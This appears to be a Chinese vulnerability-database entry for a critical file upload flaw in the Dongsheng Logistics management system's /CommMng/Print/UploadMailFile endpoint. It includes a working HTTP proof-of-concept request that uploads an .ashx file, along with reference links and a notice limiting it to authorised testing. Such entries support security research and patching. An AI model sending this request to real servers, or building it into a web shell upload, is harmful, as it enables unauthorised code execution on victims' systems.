---
title: 东胜物流 /CommMng/Print/UploadMailFile 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传,HW-2025
vendor: 东胜
product: 东胜物流
published: '2025-07-03'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/Ozdp_SKXE3FPTfElm3FzqB3TfqllkTsHm9a0HQrb46nvKm3qcaWvRxQjdR7D0bzqjpBidYiWzzeMHZ1nD1wLzUg6ZDZgQOLcrNBBphGFqfYhuBUO5_4T4A
references:
- https://mrxn.net/jswz/dongsheng-CommMng-Print-UploadMailFile-RCE.html
- https://cn-sec.com/archives/4930856.html
- https://www.ddpoc.com/DVB-2022-3888.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ihonker.com/thread-33364-1-1.html
---

# 东胜物流 /CommMng/Print/UploadMailFile 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ozdp_SKXE3FPTfElm3FzqB3TfqllkTsHm9a0HQrb46nvKm3qcaWvRxQjdR7D0bzqjpBidYiWzzeMHZ1nD1wLzUg6ZDZgQOLcrNBBphGFqfYhuBUO5_4T4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传,HW-2025
- **影响产品**：东胜物流
- **收录日期**：2025-07-03
- **PoC 状态**：Public

## 描述

东胜物流是一款专为物流企业设计的管理系统，提供多种功能以支持物流企业的日常运营。东胜物流系统中的 /CommMng/Print/UploadMailFile 接口存在文件上传漏洞，攻击者可以通过该接口上传恶意文件，可能导致服务器被控制或任意代码执行，对系统构成严重的安全威胁。

## PoC

```http
POST /CommMng/Print/UploadMailFile HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 203
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="LoadFile"; filename="1.ashx"
Content-Type: application/octet-stream

12312

------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

独立文件：[`pocs/2025/2025_东胜物流-commmng-print-uploadmailfile-文件上传漏洞.http`](../../pocs/2025/2025_东胜物流-commmng-print-uploadmailfile-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://mrxn.net/jswz/dongsheng-CommMng-Print-UploadMailFile-RCE.html
- https://cn-sec.com/archives/4930856.html
- https://www.ddpoc.com/DVB-2022-3888.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ihonker.com/thread-33364-1-1.html
